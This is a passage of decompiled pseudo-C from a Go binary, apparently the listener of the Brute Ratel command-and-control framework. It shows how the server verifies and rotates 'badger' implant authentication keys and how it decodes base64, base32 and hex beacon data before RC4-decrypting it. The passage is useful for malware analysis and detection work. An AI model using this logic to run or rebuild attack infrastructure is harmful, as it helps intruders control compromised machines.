  v52 = `encoding/json.Marshal`(&`RTYPE_map[string]interface {}`, v43);
  if ( v2 != 0 )
  {
    v38 = v2;
    v39 = v3;
    *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
    result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
    str = p_main.BadgerStagedAuthStruct->Field0.str;
    result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
    result._1 = p_main.BadgerStagedAuthStruct->Field0.len;
    Field1 = p_main.BadgerStagedAuthStruct->Field1;
    result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
    result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
    *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
    *(_OWORD *)&result._8[28] = 0;
    result._8[30] = v38;
    result._8[31] = v39;
    result._0 = str;
    result._2 = Field1;
    result._7 = 0;
  }
  else
  {
    v42 = v3;
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, L"0", 1)._1 != 0 )
    {
      if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, &unk_90EFF8, 1)._1 != 0 )
      {
        v4 = `encoding/json.Unmarshal`(v52._0, v52._1, v52._2, &`RTYPE_*main.BadgerInitAuthStruct`);
        if ( v4 == 0 )
        {
          len = p_main.BadgerInitAuthStruct->Field0.len;
          *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
          result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
          v8 = p_main.BadgerStagedAuthStruct->Field0.str;
          result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
          v10 = p_main.BadgerStagedAuthStruct->Field0.len;
          v11 = p_main.BadgerStagedAuthStruct->Field1;
          result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
          result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
          *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
          result._8[28] = result._8[0];
          result._8[29] = len;
          result._8[30] = 0;
          result._8[31] = v5;
          result._0 = v8;
          result._1 = v10;
          result._2 = v11;
          result._7 = 1;
          return result;
        }
      }
      else if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, L"3", 1)._1 != 0 )
      {
        v4 = `encoding/json.Unmarshal`(v52._0, v52._1, v52._2, &`RTYPE_*main.BadgerStagedAuthStruct`);
        if ( v4 == 0 )
        {
          v18 = p_main.BadgerStagedAuthStruct->Field0.str;
          v19 = p_main.BadgerStagedAuthStruct->Field0.len;
          *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
          result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
          v20 = p_main.BadgerStagedAuthStruct->Field0.str;
          result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
          v21 = p_main.BadgerStagedAuthStruct->Field0.len;
          v22 = p_main.BadgerStagedAuthStruct->Field1;
          result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
          result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
          *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
          result._8[28] = v18;
          result._8[29] = v19;
          result._8[30] = 0;
          result._8[31] = v5;
          result._0 = v20;
          result._1 = v21;
          result._2 = v22;
          result._7 = 2;
          return result;
        }
      }
      else
      {
        v51 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v43, &unk_90F000, 1);
        if ( v51._1 != 0 )
        {
          if ( *(RTYPE **)v51._0 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v51._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v51._0 + 8LL), &unk_90EFF8, 1)._1 != 0 )
          {
            v4 = `encoding/json.Unmarshal`(v52._0, v52._1, v52._2, &`RTYPE_*main.BadgerCheckinDownloadAuthStruct`);
            if ( v4 == 0 )
            {
              v23 = p_main.BadgerCheckinDownloadAuthStruct->Field0.str;
              v24 = p_main.BadgerCheckinDownloadAuthStruct->Field0.len;
              *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
              result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
              v25 = p_main.BadgerStagedAuthStruct->Field0.str;
              v26 = p_main.BadgerStagedAuthStruct->Field0.len;
              v27 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
              v28 = p_main.BadgerStagedAuthStruct->Field1;
              v29 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
              v30 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
              *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
              result._8[28] = v23;
              result._8[29] = v24;
              result._8[30] = 0;
              result._8[31] = v5;
              result._0 = v25;
              result._1 = v26;
              result._2 = v28;
              result._4 = v27;
              result._5 = v29;
              result._6 = v30;
              result._7 = 4;
              return result;
            }
          }
          else
          {
            v4 = `encoding/json.Unmarshal`(v52._0, v52._1, v52._2, &`RTYPE_*main.BadgerCheckinDataAuthStruct`);
            if ( v4 == 0 )
            {
              v31 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
              v32 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
              *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
              result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
              v33 = p_main.BadgerStagedAuthStruct->Field0.str;
              result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
              v34 = p_main.BadgerStagedAuthStruct->Field0.len;
              v35 = p_main.BadgerStagedAuthStruct->Field1;
              result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
              result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
              *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
              result._8[28] = v31;
              result._8[29] = v32;
              result._8[30] = 0;
              result._8[31] = v5;
              result._0 = v33;
              result._1 = v34;
              result._2 = v35;
              result._7 = 3;
              return result;
            }
          }
        }
        else
        {
          v4 = 0;
          v5 = v42;
        }
      }
      *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
      v36 = p_main.BadgerStagedAuthStruct->Field0.str;
      result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
      v37 = p_main.BadgerStagedAuthStruct->Field0.len;
      result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
      result._2 = p_main.BadgerStagedAuthStruct->Field1;
      result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
      result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
      *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
      *(_OWORD *)&result._8[28] = 0;
      result._8[30] = v4;
      result._8[31] = v5;
      result._0 = v36;
      result._1 = v37;
      result._7 = 0;
    }
    else
    {
      *(main.BadgerInitAuthStruct *)result._8 = *p_main.BadgerInitAuthStruct;
      result._0 = p_main.BadgerStagedAuthStruct->Field0.str;
      result._3 = p_main.BadgerCheckinDataAuthStruct->Field0.str;
      result._1 = p_main.BadgerStagedAuthStruct->Field0.len;
      result._4 = p_main.BadgerCheckinDataAuthStruct->Field0.len;
      result._2 = p_main.BadgerStagedAuthStruct->Field1;
      result._5 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.str;
      result._6 = p_main.BadgerCheckinDataAuthStruct->Field1.Field0.len;
      *(main.BadgerCheckinDownloadAuthStruct *)&result._8[20] = *p_main.BadgerCheckinDownloadAuthStruct;
      *(_OWORD *)&result._8[28] = 0;
      result._8[30] = 0;
      result._8[31] = v42;
      result._7 = 0;
    }
  }
  return result;
}


/* ---- main.verifyBadgerEntryAuth  @ ./brute_listener_api.go:1183  ---- */
// main.verifyBadgerEntryAuth
char __golang main.verifyBadgerEntryAuth(__int64 a1, __int64 a2, __int64 a3)
{
  __int64 v3; // r14
  __int64 v4; // rdx
  _QWORD *v5; // rax
  _QWORD *v6; // rdx
  _QWORD *v7; // rsi
  __int64 v8; // rdi
  __int64 v9; // rcx
  __int64 i; // rax
  char result; // al
  __int64 v12; // rbx
  bool v13; // sf
  bool v14; // of
  __int64 v15; // r8
  __int64 v16; // rax
  __int64 v17; // rax
  __int64 v18; // rbx
  __int64 v19; // rdx
  int v20; // r8d
  __int64 v21; // rdi
  unsigned __int64 v22; // rcx
  __int64 v23; // r10
  __int64 v24; // rax
  char *v25; // r9
  int v26; // esi
  __int64 v27; // rbx
  _QWORD *v28; // rax
  __int64 v29; // rdx
  void **v30; // r11
  _QWORD *v31; // rax
  void *v32; // rcx
  void **v33; // r11
  __int64 v34; // rax
  __int64 v35; // rax
  uint8 *v36; // rcx
  void **v37; // r11
  RTYPE *v38; // rdx
  _QWORD *v39; // rax
  void *v40; // rdx
  __int64 v41; // rax
  _QWORD *v42; // rax
  __int64 v43; // rdx
  void **v44; // r11
  RTYPE **v45; // rax
  RTYPE *v46; // rcx
  void **v47; // r11
  char v48; // [rsp+1h] [rbp-A1h]
  RTYPE *v49; // [rsp+2h] [rbp-A0h]
  __int64 v50; // [rsp+Ah] [rbp-98h]
  __int64 v51; // [rsp+12h] [rbp-90h]
  __int64 v52; // [rsp+1Ah] [rbp-88h]
  unsigned __int64 v53; // [rsp+22h] [rbp-80h]
  unsigned __int64 v54; // [rsp+22h] [rbp-80h]
  __int64 v55; // [rsp+32h] [rbp-70h]
  __int64 v56; // [rsp+3Ah] [rbp-68h]
  RTYPE *v57; // [rsp+42h] [rbp-60h]
  void *v58; // [rsp+4Ah] [rbp-58h]
  __int64 v59; // [rsp+52h] [rbp-50h] BYREF
  _QWORD *v60; // [rsp+5Ah] [rbp-48h]
  uint8 *v61; // [rsp+62h] [rbp-40h]
  __int64 v62; // [rsp+6Ah] [rbp-38h]
  char *v63; // [rsp+72h] [rbp-30h]
  __int128 v64; // [rsp+7Ah] [rbp-28h] BYREF
  __int128 v65; // [rsp+8Ah] [rbp-18h]
  __int64 v66; // [rsp+AAh] [rbp+8h]
  __int64 v67; // [rsp+AAh] [rbp+8h]
  __int64 v68; // [rsp+B2h] [rbp+10h]
  __int64 v69; // [rsp+B2h] [rbp+10h]
  __int64 v70; // [rsp+BAh] [rbp+18h]
  __int64 v71; // [rsp+BAh] [rbp+18h]
  `struct { F uintptr; .autotmp_18 string }` *`p_struct { F uintptr; .autotmp_18 string }`; // 0:rax.8
  __QWORD__BYTE v73; // 0:kr00_16.16
  _2__QWORDs v74; // 0:kr10_16.16
  __QWORD__BYTE v75; // 0:kr20_16.16

  while ( (unsigned __int64)&v59 <= *(_QWORD *)(v3 + 16) )
  {
    v67 = a1;
    v69 = a2;
    v71 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v67;
    a2 = v69;
    a3 = v71;
  }
  v66 = a1;
  v70 = a3;
  v68 = a2;
  v4 = a1;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v4 = v66;
  }
  v73 = runtime.mapaccess2_faststr(
          &`RTYPE_map[string]interface {}`,
          qword_B59100,
          *(_QWORD *)(v4 + 16),
          *(_QWORD *)(v4 + 24));
  if ( v73._1 != 0 )
  {
    if ( *(RTYPE **)v73._0 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v73._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v50 = *(_QWORD *)v73._0;
    v58 = *(void **)(v73._0 + 8LL);
    v5 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v58, "c2_authkeys", 11);
    if ( (RTYPE *)*v5 != &`RTYPE_[]string` )
      runtime.panicdottypeE(*v5, &`RTYPE_[]string`, &`RTYPE_interface {}`);
    v6 = (_QWORD *)v5[1];
    v7 = (_QWORD *)*v6;
    v60 = (_QWORD *)*v6;
    v8 = v6[1];
    v52 = v8;
    v53 = v6[2];
    v9 = v70;
    for ( i = 0; ; i = v15 + 1 )
    {
      v14 = __OFSUB__(i, v8);
      v13 = i - v8 < 0;
      if ( i >= v8 )
        break;
      v15 = i;
      v16 = 2 * i;
      if ( v7[v16 + 1] == v9 )
      {
        v56 = v15;
        if ( (unsigned __int8)runtime.memequal(v68, v7[v16], v9) != 0 )
        {
          v17 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v58, "auth_type", 9);
          if ( *(RTYPE **)v17 != &RTYPE_bool )
            runtime.panicdottypeE(*(_QWORD *)v17, &RTYPE_bool, &`RTYPE_interface {}`);
          if ( **(_BYTE **)(v17 + 8) != 0 )
          {
            v18 = v52;
            v19 = v52 - 1;
            v20 = v56;
            v21 = v52 - v56;
            v22 = v53;
            v23 = 16 * (v56 + 1);
            v24 = (__int64)v60;
            v25 = (char *)v60 + (v23 & ((__int64)(1 - (v53 - v56)) >> 63));
            v26 = v52 - v56 - 1;
            if ( v53 < v52 - 1 )
            {
              v63 = (char *)v60 + (v23 & ((__int64)(1 - (v53 - v56)) >> 63));
              v24 = runtime.growslice(v52 - v56 - 1, &RTYPE_string);
              v26 = v52 - v56 - 1;
              v21 = v52 - v56;
              LODWORD(v25) = (_DWORD)v63;
              v19 = v27;
              v18 = v52;
            }
            v54 = v22;
            v55 = v19;
            v60 = (_QWORD *)v24;
            runtime.typedslicecopy(
              (unsigned int)&RTYPE_string,
              v24 + (((__int64)(v18 - v21 - v22) >> 63) & (16 * (v18 - v21))),
              v19 - (v18 - v21),
              (_DWORD)v25,
              v26,
              v20,
              (_DWORD)v25,
              v23,
              ((__int64)(v18 - v21 - v22) >> 63) & (16 * (v18 - v21)));
            v62 = runtime.convTslice(v60, v55, v54);
            v28 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v58, "c2_authkeys", 11);
            *v28 = &`RTYPE_[]string`;
            if ( dword_B89DB0 != 0 )
            {
              v30 = runtime.gcWriteBarrier2();
              v29 = v62;
              *v30 = (void *)v62;
              v30[1] = (void *)v28[1];
            }
            else
            {
              v29 = v62;
            }
            v28[1] = v29;
            v31 = (_QWORD *)runtime.mapassign_faststr(
                              &`RTYPE_map[string]interface {}`,
                              qword_B59100,
                              *(_QWORD *)(v66 + 16),
                              *(_QWORD *)(v66 + 24));
            *v31 = v50;
            if ( dword_B89DB0 != 0 )
            {
              v33 = runtime.gcWriteBarrier2();
              v32 = v58;
              *v33 = v58;
              v33[1] = (void *)v31[1];
            }
            else
            {
              v32 = v58;
            }
            v31[1] = v32;
            v64 = 0;
            v65 = 0;
            v34 = runtime.convTstring(*(_QWORD *)(v66 + 16), *(_QWORD *)(v66 + 24));
            *(_QWORD *)&v64 = &RTYPE_string;
            *((_QWORD *)&v64 + 1) = v34;
            v35 = runtime.convTstring(v68, v70);
            *(_QWORD *)&v65 = &RTYPE_string;
            *((_QWORD *)&v65 + 1) = v35;
            v74 = fmt.Sprintf("Removed authentication key [%s] => %s", 37, &v64, 2, 2);
            v61 = (uint8 *)v74._0;
            `p_struct { F uintptr; .autotmp_18 string }` = (`struct { F uintptr; .autotmp_18 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_18 string }`);
            `p_struct { F uintptr; .autotmp_18 string }`->.F = (uintptr)main.verifyBadgerEntryAuth.func1;
            `p_struct { F uintptr; .autotmp_18 string }`->.autotmp_18.len = v74._1;
            if ( dword_B89DB0 != 0 )
            {
              v37 = runtime.gcWriteBarrier1();
              v36 = v61;
              *v37 = v61;
            }
            else
            {
              v36 = v61;
            }
            `p_struct { F uintptr; .autotmp_18 string }`->.autotmp_18.str = v36;
            runtime.newproc(`p_struct { F uintptr; .autotmp_18 string }`);
            v59 = *(_QWORD *)(v66 + 16);
            v51 = *(_QWORD *)(v66 + 24);
            v75 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v59, v51);
            if ( v75._1 != 0 )
            {
              v38 = *(RTYPE **)v75._0;
              v49 = *(RTYPE **)v75._0;
              v57 = *(RTYPE **)(v75._0 + 8LL);
              if ( v55 != 0 )
              {
                v41 = runtime.convTstring(*v60, v60[1]);
                if ( v49 != &`RTYPE_map[string]interface {}` )
                  runtime.panicdottypeE(v49, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                v62 = v41;
                v42 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v57, "c2_auth", 7);
                *v42 = &RTYPE_string;
                if ( dword_B89DB0 != 0 )
                {
                  v44 = runtime.gcWriteBarrier2();
                  v43 = v62;
                  *v44 = (void *)v62;
                  v44[1] = (void *)v42[1];
                }
                else
                {
                  v43 = v62;
                }
                v42[1] = v43;
              }
              else
              {
                if ( v38 != &`RTYPE_map[string]interface {}` )
                  runtime.panicdottypeE(v38, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                v39 = (_QWORD *)runtime.mapassign_faststr(
                                  &`RTYPE_map[string]interface {}`,
                                  *(_QWORD *)(v75._0 + 8LL),
                                  "c2_auth",
                                  7);
                *v39 = &RTYPE_string;
                if ( dword_B89DB0 != 0 )
                {
                  v40 = (void *)v39[1];
                  *runtime.gcWriteBarrier1() = v40;
                }
                v39[1] = &unk_910EE0;
              }
              v45 = (RTYPE **)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v59, v51);
              *v45 = v49;
              if ( dword_B89DB0 != 0 )
              {
                v47 = runtime.gcWriteBarrier2();
                v46 = v57;
                *v47 = v57;
                v47[1] = v45[1];
                v14 = __OFSUB__(v56, v52);
                v13 = v56 - v52 < 0;
              }
              else
              {
                v14 = __OFSUB__(v56, v52);
                v13 = v56 - v52 < 0;
                v46 = v57;
              }
              v45[1] = v46;
            }
            else
            {
              v14 = __OFSUB__(v56, v52);
              v13 = v56 - v52 < 0;
            }
          }
          else
          {
            v14 = __OFSUB__(v56, v52);
            v13 = v56 - v52 < 0;
          }
          break;
        }
        v9 = v70;
        v7 = v60;
        v8 = v52;
        v15 = v56;
      }
    }
    result = v13 ^ v14;
  }
  else
  {
    result = 0;
  }
  v12 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v12 != 0 )
  {
    v48 = result;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v12);
    return v48;
  }
  return result;
}


/* ---- main.verifyBadgerEntryAuth.func1  @ ./brute_listener_api.go:1196  ---- */


/* ---- main.extract_badger_post_data  @ ./brute_listener_api.go:1215  ---- */
// main.extract_badger_post_data
`map[string]interface {}` __golang main.extract_badger_post_data(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  `map[string]interface {}` *v7; // rdx
  void **v8; // r11
  __int64 v9; // rdi
  signed __int64 v10; // rax
  unsigned __int64 v11; // rcx
  uint8 *v12; // rbx
  uint8 *v14; // rcx
  void **v15; // r11
  strings.Reader *v16; // rcx
  void **v17; // r11
  `encoding/base32.Encoding` *v18; // rcx
  void **v19; // r11
  `encoding/base32.newlineFilteringReader` *v20; // rcx
  void **v21; // r11
  __int64 v22; // rdx
  unsigned __int64 v23; // rax
  __int64 v24; // rbx
  signed __int64 v25; // [rsp+8h] [rbp-C8h]
  signed __int64 v26; // [rsp+10h] [rbp-C0h]
  _BYTE v27[32]; // [rsp+18h] [rbp-B8h] BYREF
  _BYTE v28[24]; // [rsp+38h] [rbp-98h] BYREF
  char v29; // [rsp+50h] [rbp-80h] BYREF
  _BYTE v30[32]; // [rsp+58h] [rbp-78h] BYREF
  _BYTE v31[32]; // [rsp+78h] [rbp-58h] BYREF
  strings.Reader *v32; // [rsp+98h] [rbp-38h]
  uint8 *v33; // [rsp+A0h] [rbp-30h]
  uint8 *v34; // [rsp+A8h] [rbp-28h]
  __int64 v35; // [rsp+B0h] [rbp-20h]
  `encoding/base32.newlineFilteringReader` *v36; // [rsp+B8h] [rbp-18h]
  `map[string]interface {}` *`p_map[string]interface {}`; // [rsp+C0h] [rbp-10h]
  __int64 v38; // [rsp+D8h] [rbp+8h]
  __int64 v39; // [rsp+D8h] [rbp+8h]
  __int64 v40; // [rsp+E0h] [rbp+10h]
  __int64 v41; // [rsp+E0h] [rbp+10h]
  __int64 v42; // [rsp+E8h] [rbp+18h]
  __int64 v43; // [rsp+F0h] [rbp+20h]
  __int64 v44; // [rsp+F0h] [rbp+20h]
  __int64 v45; // [rsp+F8h] [rbp+28h]
  __int64 v46; // [rsp+F8h] [rbp+28h]
  strings.Reader *p_strings.Reader; // 0:rax.8
  `encoding/base32.newlineFilteringReader` *`p_encoding/base32.newlineFilteringReader`; // 0:rax.8
  `encoding/base32.decoder` *`p_encoding/base32.decoder`; // 0:rax.8
  _2__QWORDs v50; // 0:kr00_16.16
  _2__QWORDs v51; // 0:kr10_16.16
  _3__QWORDs v52; // 0:kr80_24.24
  _3__QWORDs v53; // 0:krA8_24.24
  _3__QWORDs v54; // 0:krC0_24.24
  _3__QWORDs v55; // 0:krE8_24.24
  _3__QWORDs v56; // 0:kr100_24.24
  _3__QWORDs v57; // 0:kr128_24.24
  _4__QWORDs v58; // 0:kr20_32.32
  _4__QWORDs All; // 0:kr40_32.32

  while ( (unsigned __int64)&v29 <= *(_QWORD *)(v5 + 16) )
  {
    v39 = a1;
    v41 = a2;
    v42 = a3;
    v44 = a4;
    v46 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v39;
    a2 = v41;
    a3 = v42;
    a4 = v44;
    a5 = v46;
  }
  v45 = a5;
  v40 = a2;
  v43 = a4;
  v38 = a1;
  `p_map[string]interface {}` = (`map[string]interface {}` *)runtime.newobject(&`RTYPE_map[string]interface {}`);
  v6 = runtime.makemap_small(`p_map[string]interface {}`);
  if ( dword_B89DB0 != 0 )
  {
    v8 = runtime.gcWriteBarrier2();
    *v8 = (void *)v6;
    v7 = `p_map[string]interface {}`;
    v8[1] = *`p_map[string]interface {}`;
  }
  else
  {
    v7 = `p_map[string]interface {}`;
  }
  *v7 = (`map[string]interface {}`)v6;
  if ( v45 == 6 )
  {
    v9 = v43;
    if ( *(_DWORD *)v43 == 1702060354 && *(_WORD *)(v43 + 4) == 13366 )
    {
      v50 = runtime.slicebytetostring(v31, v38, v40);
      v58 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v50._0, v50._1);
      if ( v58._3 != 0 )
        return nullptr;
      v10 = v58._2;
      v11 = v58._1;
      v12 = (uint8 *)v58._0;
      goto LABEL_39;
    }
    if ( *(_DWORD *)v43 == 1702060354 && *(_WORD *)(v43 + 4) == 12851 )
    {
      v51 = runtime.slicebytetostring(0, v38, v40);
      v33 = (uint8 *)v51._0;
      p_strings.Reader = (strings.Reader *)runtime.newobject(&RTYPE_strings.Reader);
      p_strings.Reader->s.len = v51._1;
      if ( dword_B89DB0 != 0 )
      {
        v15 = runtime.gcWriteBarrier1();
        v14 = v33;
        *v15 = v33;
      }
      else
      {
        v14 = v33;
      }
      v32 = p_strings.Reader;
      p_strings.Reader->s.str = v14;
      p_strings.Reader->i = 0;
      p_strings.Reader->prevRune = -1;
      v35 = qword_B59390;
      `p_encoding/base32.newlineFilteringReader` = (`encoding/base32.newlineFilteringReader` *)runtime.newobject(&`RTYPE_encoding/base32.newlineFilteringReader`);
      `p_encoding/base32.newlineFilteringReader`->wrapped.tab = `go.itab.*strings.Reader,*io.Reader`;
      if ( dword_B89DB0 != 0 )
      {
        v17 = runtime.gcWriteBarrier1();
        v16 = v32;
        *v17 = v32;
      }
      else
      {
        v16 = v32;
      }
      v36 = `p_encoding/base32.newlineFilteringReader`;
      `p_encoding/base32.newlineFilteringReader`->wrapped.data = v16;
      `p_encoding/base32.decoder` = (`encoding/base32.decoder` *)runtime.newobject(&`RTYPE_encoding/base32.decoder`);
      if ( dword_B89DB0 != 0 )
      {
        v19 = runtime.gcWriteBarrier1();
        v18 = (`encoding/base32.Encoding` *)v35;
        *v19 = (void *)v35;
      }
      else
      {
        v18 = (`encoding/base32.Encoding` *)v35;
      }
      `p_encoding/base32.decoder`->enc = v18;
      `p_encoding/base32.decoder`->r.tab = `go.itab.*base32.newlineFilteringReader,*io.Reader`;
      if ( dword_B89DB0 != 0 )
      {
        v21 = runtime.gcWriteBarrier1();
        v20 = v36;
        *v21 = v36;
      }
      else
      {
        v20 = v36;
      }
      `p_encoding/base32.decoder`->r.data = v20;
      All = io.ReadAll(`go.itab.*base32.decoder,*io.Reader`, `p_encoding/base32.decoder`);
      if ( All._3 != 0 )
        return nullptr;
      v10 = All._2;
      v11 = All._1;
      v12 = (uint8 *)All._0;
      goto LABEL_39;
    }
  }
  else
  {
    v9 = v43;
  }
  if ( v45 == 3 )
  {
    if ( *(_WORD *)v9 == 25928 )
    {
      if ( *(_BYTE *)(v9 + 2) == 120 )
      {
        runtime.slicebytetostring(v30, v38, v40);
        v52 = runtime.stringtoslicebyte(v28);
        v34 = (uint8 *)v52._0;
        v23 = `encoding/hex.Decode`(v52._0, v52._1, v22, v52._2, v52._2);
        if ( v52._2 < v23 )
          runtime.panicSliceAcap(v23, v24, v23);
        if ( v24 != 0 )
          return nullptr;
        v11 = v23;
        v12 = v34;
        v10 = v52._2;
      }
      else
      {
        v10 = 0;
        v11 = 0;
        v12 = nullptr;
      }
    }
    else
    {
      v10 = 0;
      v11 = 0;
      v12 = nullptr;
    }
  }
  else
  {
    v10 = 0;
    v11 = 0;
    v12 = nullptr;
  }
LABEL_39:
  v26 = v10;
  v34 = v12;
  v25 = v11;
  v53 = runtime.stringtoslicebyte(v27);
  v54 = main.rc4EncryptDllToBytes(v34, v25, v26, v53._0, v53._1, v53._2);
  v55 = bytes.Trim(v54._0, v54._1, v54._2, &unk_910A88, 1);
  if ( `encoding/json.Unmarshal`(v55._0, v55._1, v55._2, &`RTYPE_*map[string]interface {}`) != 0
    && (v56 = main.rc4EncryptDllToBytes(v34, v25, v26, qword_B59A30, qword_B59A38, qword_B59A40),
        v57 = bytes.Trim(v56._0, v56._1, v56._2, &unk_910A88, 1),
        `encoding/json.Unmarshal`(v57._0, v57._1, v57._2, &`RTYPE_*map[string]interface {}`) != 0) )
  {
    return nullptr;
  }
  else
  {
    return *`p_map[string]interface {}`;
  }
}


/* ---- main.process_badger_authentication  @ ./brute_listener_api.go:1251  ---- */
// main.process_badger_authentication
_7__QWORDs __golang main.process_badger_authentication(
        __int64 a1,
        char *a2,
        unsigned __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        _QWORD *a8,
        __int64 a9,
        __int64 a10,
        __int64 a11,
        __int64 a12,
        __int64 a13,
        __int64 a14,
        __int64 a15,
        __int64 a16,
        __int64 a17,
        __int64 a18,
        __int64 a19,
        __int64 a20,
        __int64 a21,
        __int64 a22,
        __int64 a23,
        __int64 a24,
        __int64 a25,
        __int64 a26,
        __int64 a27,
        __int64 a28,
        __int64 a29)
{
  __int64 v29; // r14
  void *v30; // r8
  __int64 v31; // rdx
  char *v32; // r9
  char *v33; // r8
  __int64 v34; // r8
  __int64 v35; // rax
  unsigned __int64 v36; // rdx
  __int64 v37; // rsi
  __int64 v38; // rbx
  unsigned __int64 v39; // rdi
  __int64 v40; // rax
  __int64 v41; // rcx
  __int64 v42; // rdx
  __int64 v43; // rsi
  _QWORD *v44; // rax
  __int64 *v45; // rdx
  unsigned __int32 v46; // edx
  __int64 v47; // rax
  uint8 *v48; // rcx
  void **v49; // r11
  unsigned __int32 v57; // ecx
  __int64 v58; // rax
  _QWORD *v59; // rax
  __int64 v60; // rdx
  void **v61; // r11
  __int64 *v62; // rax
  unsigned __int64 v63; // rbx
  __int64 v64; // rdx
  __int64 v65; // rax
  __int64 *v66; // rdx
  __int64 v67; // rcx
  void **v68; // r11
  __int64 v69; // rcx
  __int64 v70; // r10
  void **v71; // r11
  __int64 v72; // rbx
  __int64 v73; // r9
  bool v74; // zf
  unsigned __int64 v75; // rax
  char *v76; // rcx
  __int64 v77; // rbx
  __int64 v78; // rsi
  __int64 v79; // rdx
  __int64 v80; // rsi
  __int64 v81; // rdx
  __int64 v82; // rdx
  __int64 v83; // rsi
  __int64 v84; // r8
  __int64 v85; // rbx
  __int64 v86; // r9
  __int64 v87; // r8
  __int64 v88; // rsi
  void **v89; // rax
  void *v90; // rdx
  void **v91; // r11
  __int64 v92; // rbx
  __int64 v93; // rdi
  __int64 v94; // r8
  __int64 v95; // rax
  unsigned __int32 v96; // r11d
  __int64 v97; // rax
  unsigned __int64 v98; // rbx
  __int64 v99; // rdx
  bool v100; // zf
  char *v101; // r11
  uint8 *v102; // rbx
  void **v103; // r11
  _QWORD *v104; // rax
  __int64 v105; // rdx
  void **v106; // r11
  _QWORD *v107; // rax
  __int64 v108; // rcx
  void **v109; // r11
  _QWORD *v110; // rax
  __int64 v111; // rdx
  void **v112; // r11
  _QWORD *v113; // rax
  __int64 v114; // rdx
  void **v115; // r11
  _QWORD *v116; // rax
  __int64 v117; // rdx
  void **v118; // r11
  _QWORD *v119; // rax
  __int64 v120; // rdx
  void **v121; // r11
  _QWORD *v122; // rax
  __int64 v123; // rdx
  void **v124; // r11
  _QWORD *v125; // rax
  __int64 v126; // rdx
  void **v127; // r11
  _QWORD *v128; // rax
  __int64 v129; // rdx
